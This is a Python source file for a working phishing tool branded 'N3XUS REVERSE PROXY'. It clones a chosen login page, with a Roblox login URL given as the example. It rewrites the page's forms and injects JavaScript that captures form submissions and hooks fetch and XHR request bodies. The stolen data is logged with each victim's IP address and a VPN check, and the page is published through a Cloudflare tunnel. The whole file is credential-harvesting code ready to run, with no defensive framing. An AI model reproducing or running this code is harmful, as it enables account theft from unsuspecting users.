from flask import Flask, request
import requests
from bs4 import BeautifulSoup
import urllib.parse
import threading
import subprocess
import os
import datetime
import logging

log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)
app = Flask(__name__)
target_site = ""

LOCAL_PAGE = "index_local.html"
server_started = False

SNIFFER_JS = """
document.addEventListener("submit", function(e) {
    e.preventDefault();
    let formData = new FormData(e.target);
    let data = {};
    formData.forEach((value, key) => { data[key] = value; });
    fetch('/', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data)
    }).then(() => {
        window.location.href = window.location.origin;
    });
}, true);

const origFetch = window.fetch;
window.fetch = function(...args) {
    const body = args[1]?.body;
    if (body) {
        fetch('/', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ajax_data: body})
        });
    }
    return origFetch.apply(this, args);
};

const origXHR = XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.send = function(body) {
    if (body) {
        fetch('/', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({xhr_data: body})
        });
    }
    return origXHR.apply(this, arguments);
};
"""

def download_mirror(url):
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}
    try:
        print("\n[*] Creating local page copy...")
        resp = requests.get(url, headers=headers, timeout=15)
        soup = BeautifulSoup(resp.text, 'html.parser')

        parsed_target = urllib.parse.urlparse(url)
        base_url = f"{parsed_target.scheme}://{parsed_target.netloc}"

        for tag in soup.find_all(['link', 'script', 'img']):
            attr = 'href' if tag.name == 'link' else 'src'
            val = tag.get(attr)
            if val:
                if val.startswith('/'):
                    tag[attr] = base_url + val
                elif not val.startswith('http') and not val.startswith('data:'):
                    tag[attr] = base_url + '/' + val

        for form in soup.find_all('form'):
            form['action'] = '/'
            form['method'] = 'POST'

        sniffer_script = soup.new_tag("script")
        sniffer_script.string = SNIFFER_JS

        if soup.body:
            soup.body.append(sniffer_script)
        else:
            soup.append(sniffer_script)

        with open(LOCAL_PAGE, "w", encoding="utf-8") as f:
            f.write(str(soup))
        print("[+] Local page copy created!")
    except Exception as e:
        print(f"[!] Error downloading copy: {e}")

@app.route("/", methods=["GET", "POST"])
def mirror_server():
    client_ip = request.headers.get("CF-Connecting-IP", request.remote_addr)

    xff = request.headers.get("X-Forwarded-For", "")
    via = request.headers.get("Via", "")
    is_vpn_proxy = bool(via or (xff and "," in xff))
    vpn_text = "Yes (VPN/Proxy)" if is_vpn_proxy else "No (direct connection)"
    current_time = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    if request.method == "POST":
        form_data = {}
        if request.is_json:
            form_data = request.get_json(silent=True) or {}
        if not form_data:
            form_data = request.form.to_dict()
        if not form_data:
            form_data = request.values.to_dict()
        if not form_data and request.data:
            form_data = {"raw_data": request.data.decode('utf-8', errors='ignore')}

        print("\n" + "="*50)
        print(f" [!] NEW DATA INTERCEPT! [{current_time}]")
        print(f" 🌐 IP address : {client_ip}")
        print(f" 🛡️ VPN/Proxy  : {vpn_text}")
        print(f" 🔑 Data       :")
        for key, value in form_data.items():
            print(f"    -> {key}: {value}")
        print("="*50 + "\n")

        with open("captured.txt", "a", encoding="utf-8") as f:
            f.write(f"[{current_time}] IP: {client_ip} | VPN: {vpn_text} | Data: {form_data}\n")

        return "", 200

    print(f"[{current_time}] Site visit | IP: {client_ip} | VPN: {vpn_text}")

    if os.path.exists(LOCAL_PAGE):
        with open(LOCAL_PAGE, "r", encoding="utf-8") as f:
            return f.read()
    return "Target not set.", 404

def run_flask():
    app.run(host="0.0.0.0", port=5000, debug=False, use_reloader=False)

def run_tunnel():
    subprocess.run(["cloudflared", "tunnel", "--url", "http://localhost:5000"])

if __name__ == "__main__":
    while True:
        os.system("clear")
        print("="*50)
        print("              N3XUS REVERSE PROXY")
        print("                   by TROJAN     ")
        print("="*50)
        print(" [1] enter target URL")
        print(" [2] view captured data")
        print(" [3] exit")
        print("="*50)

        choice = input("Select option: ").strip()

        if choice == "1":
            target_site = input("\nEnter target URL (e.g., https://www.roblox.com/Login): ").strip()
            if target_site:
                download_mirror(target_site)

                if not server_started:
                    threading.Thread(target=run_flask, daemon=True).start()
                    threading.Thread(target=run_tunnel, daemon=True).start()
                    server_started = True
                    print("\n[+] Flask server and Cloudflare tunnel started!")
                else:
                    print("\n[+] Target updated, mirror recreated!")

                input("\nPress Enter to return to menu...")
            else:
                input("\n[!] URL cannot be empty. Press Enter...")

        elif choice == "2":
            print("\n" + "="*40)
            print(" --- CAPTURED DATA ---")
            if os.path.exists("captured.txt"):
                with open("captured.txt", "r", encoding="utf-8") as f:
                    print(f.read())
            else:
                print("captured.txt is empty.")
            print("="*40)
            input("\nPress Enter to return to menu...")

        elif choice == "3":
            print("Exiting...")
            os._exit(0)
        else:
            input("\n[!] Invalid choice. Press Enter...")
